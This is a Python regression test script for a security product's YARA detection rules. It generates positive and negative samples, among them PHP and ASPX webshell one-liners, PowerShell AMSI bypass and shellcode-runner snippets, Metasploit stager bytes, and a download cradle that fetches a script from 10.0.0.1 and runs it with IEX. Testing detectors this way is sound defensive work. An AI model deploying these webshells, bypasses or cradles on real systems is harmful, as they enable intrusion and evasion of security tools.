#!/usr/bin/env python3
"""YARA rule regression tests (requires the `yara` command line tool).

Creates crafted positive and negative samples in a temporary directory and
checks that the shipped rules match exactly the expected files. Because
detected files are deleted automatically, false positives are treated as
failures, and the repository itself is scanned as a smoke test.
"""
import pathlib
import shutil
import subprocess
import sys
import tempfile

ROOT = pathlib.Path(__file__).resolve().parent.parent
RULES = ROOT / "rules" / "yara"

EICAR = bytes.fromhex(
    "58354F2150254041505B345C505A58353428505E2937434329377D2445494341522D5354414E44"
    "4152442D414E544956495255532D544553542D46494C452124482B482A")
PE = b"MZ" + b"\x00" * 200

POSITIVES = {
    "eicar.com": (EICAR, "Bastion_Test_EICAR"),
    "note.txt": (b"ATTENTION! All your files are encrypted. To decrypt them buy bitcoin and visit "
                 b"http://abcdef.onion using Tor Browser.", "Bastion_Ransomware_Note"),
    "shell.php": (b"<?php @eval(base64_decode($_POST['z'])); ?>", "Bastion_Webshell_PHP_Generic"),
    "shell2.php": (b"<?php system($_GET['cmd']); ?>", "Bastion_Webshell_PHP_Generic"),
    "cmd.aspx": (b'<%@ Page Language="C#" %><% var p = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + '
                 b'Request.Form["c"]); System.Diagnostics.Process.Start(p); %>', "Bastion_Webshell_ASPX_Command"),
    "mimi.exe": (PE + b"gentilkiwi Benjamin DELPY sekurlsa::logonpasswords " + "mimilib".encode("utf-16le"),
                 "Bastion_HackTool_Mimikatz"),
    "beacon.bin": (b"\x00%s as %s\\%s: %d\x00Could not connect to pipe (%s): %d\x00I'm already in SMB mode\x00",
                   "Bastion_C2_CobaltStrike_Beacon"),
    "Invoke-Mimikatz.ps1": (b"function Invoke-Mimikatz\n{\n param()\n}\n", "Bastion_HackTool_PowerSploit_Scripts"),
    "wcry.exe": (PE + b"tasksche.exe\x00WNcry@2ol7\x00", "Bastion_Ransomware_WannaCry"),
    "xmrig.exe": (PE + b"xmrig 6.21 stratum+tcp://pool:3333 --donate-level 1", "Bastion_PUA_XMRig_Miner"),
    "rubeus.exe": (PE + "Rubeus asktgt kerberoast asreproast /ticket:".encode("utf-16le"), "Bastion_HackTool_Rubeus"),
    "meterpreter.dll": (PE + b"metsrv.dll\x00ReflectiveLoader\x00", "Bastion_C2_Meterpreter"),
}

# Rules with scope = "memory" (memory.yar) only run on process memory; they
# are tested on memory-like blobs and kept out of the file sweeps below.
MEMORY_RULES = "memory.yar"
MEMORY_POSITIVES = {
    "lsass_dumper.mem": (b"\x00" * 64 + "sekurlsa::logonpasswords".encode("utf-16le") + b"\x00gentilkiwi\x00mimilib\x00",
                         "Bastion_Memory_Mimikatz"),
    "stager_x64.mem": (b"\x90" * 16 + bytes.fromhex("FC4883E4F0E8C0000000415141505251564831D265488B5260") + b"\x00" * 32,
                       "Bastion_Memory_Metasploit_Shellcode"),
    "stager_x86.mem": (bytes.fromhex("FCE8820000006089E531C0648B5030") + b"\x00" * 32,
                       "Bastion_Memory_Metasploit_Shellcode"),
    "reflective.mem": (b"MZ" + b"\x00" * 0x3A + (0x80).to_bytes(4, "little") + b"\x00" * (0x80 - 0x40) + b"PE\x00\x00"
                       + b"\x00" * 64 + b"ReflectiveLoader\x00",
                       "Bastion_Memory_Reflective_Loader_PE"),
}
MEMORY_NEGATIVES = {
    "jit_code.mem": bytes.fromhex("554889E54883EC20") * 64,
    "notes.mem": "We discussed sekurlsa today.".encode("utf-16le"),
}

# Rules with scope = "script" (scripts.yar) only run on AMSI content, which is
# UTF-16 for PowerShell and Windows Script Host.
SCRIPT_RULES = "scripts.yar"
def u16(t): return t.encode("utf-16le")
SCRIPT_POSITIVES = {
    "marker.ps1": (u16("Write-Host 'BASTION-AMSI-TEST-7F3A1C'"), "Bastion_Script_AMSI_Test"),
    "bypass.ps1": (u16("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed',"
                       "'NonPublic,Static').SetValue($null,$true)"), "Bastion_Script_AMSI_Bypass"),
    "patch.ps1": (u16("$a=[Win32]::GetProcAddress([Win32]::LoadLibrary('amsi.dll'),'AmsiScanBuffer');"
                      "[Win32]::VirtualProtect($a,[uint32]5,0x40,[ref]$p)"), "Bastion_Script_AMSI_Bypass"),
    "reflect.ps1": (u16("$b=[Convert]::FromBase64String('TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAA');"
                        "[System.Reflection.Assembly]::Load($b)"), "Bastion_Script_Reflective_Assembly_Load"),
    "runner.ps1": (u16("Add-Type -TypeDefinition $src; $m=[K32]::VirtualAlloc(0,$sc.Length,0x3000,0x40);"
                       "[System.Runtime.InteropServices.Marshal]::Copy($sc,0,$m,$sc.Length);[K32]::CreateThread(0,0,$m,0,0,0)"),
                   "Bastion_Script_Shellcode_Runner"),
    "empire.ps1": (u16("function Invoke-Kerberoast { param($Identity) }"), "Bastion_Script_Offensive_Framework"),
    "cradle.ps1": (u16("IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.1/a.ps1')"),
                   "Bastion_Script_Download_Cradle"),
    "cradle.js": (b"var x=new ActiveXObject('Msxml2.XMLHTTP'); /* Invoke-WebRequest | IEX */", "Bastion_Script_Download_Cradle"),
}
SCRIPT_NEGATIVES = {
    "admin.ps1": u16("Get-Service | Where-Object Status -eq Running | Export-Csv services.csv; "
                     "Invoke-WebRequest https://example.com/file.zip -OutFile file.zip"),
    "docs.ps1": u16("# This module detects Invoke-Mimikatz usage and AmsiUtils tampering in logs."),
    "base64.ps1": u16("$cert=[Convert]::FromBase64String($pem)"),
    "interop.ps1": u16("Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.MessageBox]::Show('hi')"),
}

NEGATIVES = {
    "eicar_embedded.txt": b"prefix " + EICAR,
    "article.txt": b"Ransomware encrypts files and demands bitcoin. Defenders should keep backups.",
    "index.php": b"<?php echo htmlspecialchars($_GET['name']); system('date'); ?>",
    "default.aspx": b'<%@ Page Language="C#" %><% Response.Write(Request.QueryString["q"]); %>',
    "tool.exe": PE + b"This program mentions sekurlsa once.",
    "notes.txt": b"Today we discussed Invoke-Mimikatz detections and Rubeus asktgt.",
    "miner_article.html": b"<html>How to detect xmrig and stratum+tcp:// traffic</html>",
}


def run_yara(rules_file, target):
    out = subprocess.run(["yara", "-r", "-w", str(rules_file), str(target)], capture_output=True, text=True)
    if out.returncode != 0:
        print(out.stderr)
        raise SystemExit("yara failed")
    hits = {}
    for line in out.stdout.splitlines():
        rule, _, path = line.partition(" ")
        hits.setdefault(pathlib.Path(path).name, set()).add(rule)
    return hits


def main():
    if not shutil.which("yara"):
        raise SystemExit("yara command line tool not found")
    failures = 0
    with tempfile.TemporaryDirectory() as tmp:
        tmp = pathlib.Path(tmp)
        combined = tmp / "all.yar"
        combined.write_text("\n".join(p.read_text() for p in sorted(RULES.glob("*.yar"))
                                      if p.name not in (MEMORY_RULES, SCRIPT_RULES)))
        scripts = tmp / "scripts.yar"
        scripts.write_text((RULES / SCRIPT_RULES).read_text())
        for d, samples in (("spos", SCRIPT_POSITIVES), ("sneg", SCRIPT_NEGATIVES)):
            (tmp / d).mkdir()
            for name, data in samples.items():
                (tmp / d / name).write_bytes(data[0] if d == "spos" else data)
        script_hits = run_yara(scripts, tmp / "spos")
        for name, (_, rule) in SCRIPT_POSITIVES.items():
            got = script_hits.get(name, set())
            if got != {rule}:
                failures += 1
                print(f"FAIL script positive {name}: expected {{{rule}}}, got {got}")
        for name, rules in run_yara(scripts, tmp / "sneg").items():
            failures += 1
            print(f"FAIL script negative {name}: unexpected {rules}")
        memory = tmp / "memory.yar"
        memory.write_text((RULES / MEMORY_RULES).read_text())
        for d, samples in (("mpos", MEMORY_POSITIVES), ("mneg", MEMORY_NEGATIVES)):
            (tmp / d).mkdir()
            for name, data in samples.items():
                (tmp / d / name).write_bytes(data[0] if d == "mpos" else data)
        mem_hits = run_yara(memory, tmp / "mpos")
        for name, (_, rule) in MEMORY_POSITIVES.items():
            got = mem_hits.get(name, set()) - {"Bastion_Memory_Private_PE_Image"}
            if got != {rule}:
                failures += 1
                print(f"FAIL memory positive {name}: expected {{{rule}}}, got {got}")
        if "Bastion_Memory_Private_PE_Image" not in mem_hits.get("reflective.mem", set()):
            failures += 1
            print("FAIL memory positive reflective.mem: PE heuristic did not match")
        for name, rules in run_yara(memory, tmp / "mneg").items():
            failures += 1
            print(f"FAIL memory negative {name}: unexpected {rules}")
        for d, samples in (("pos", POSITIVES), ("neg", NEGATIVES)):
            (tmp / d).mkdir()
            for name, data in samples.items():
                (tmp / d / name).write_bytes(data[0] if d == "pos" else data)

        pos_hits = run_yara(combined, tmp / "pos")
        for name, (_, rule) in POSITIVES.items():
            got = pos_hits.get(name, set())
            if got != {rule}:
                failures += 1
                print(f"FAIL positive {name}: expected {{{rule}}}, got {got}")
        neg_hits = run_yara(combined, tmp / "neg")
        for name, rules in neg_hits.items():
            failures += 1
            print(f"FAIL negative {name}: unexpected {rules}")

        # The repository (sources, docs, sigma rules) must not trigger anything
        # except the YARA rule files themselves.
        repo_hits = run_yara(combined, ROOT / "src")
        repo_hits.update(run_yara(combined, ROOT / "rules" / "sigma"))
        repo_hits.update(run_yara(combined, ROOT / "docs") if (ROOT / "docs").exists() else {})
        for name, rules in repo_hits.items():
            failures += 1
            print(f"FAIL repository file {name} matches {rules}")

    total = len(POSITIVES) + len(NEGATIVES) + len(MEMORY_POSITIVES) + len(MEMORY_NEGATIVES) + \
        len(SCRIPT_POSITIVES) + len(SCRIPT_NEGATIVES)
    print(f"yara tests: {total} samples, {failures} failures")
    sys.exit(1 if failures else 0)


if __name__ == "__main__":
    main()
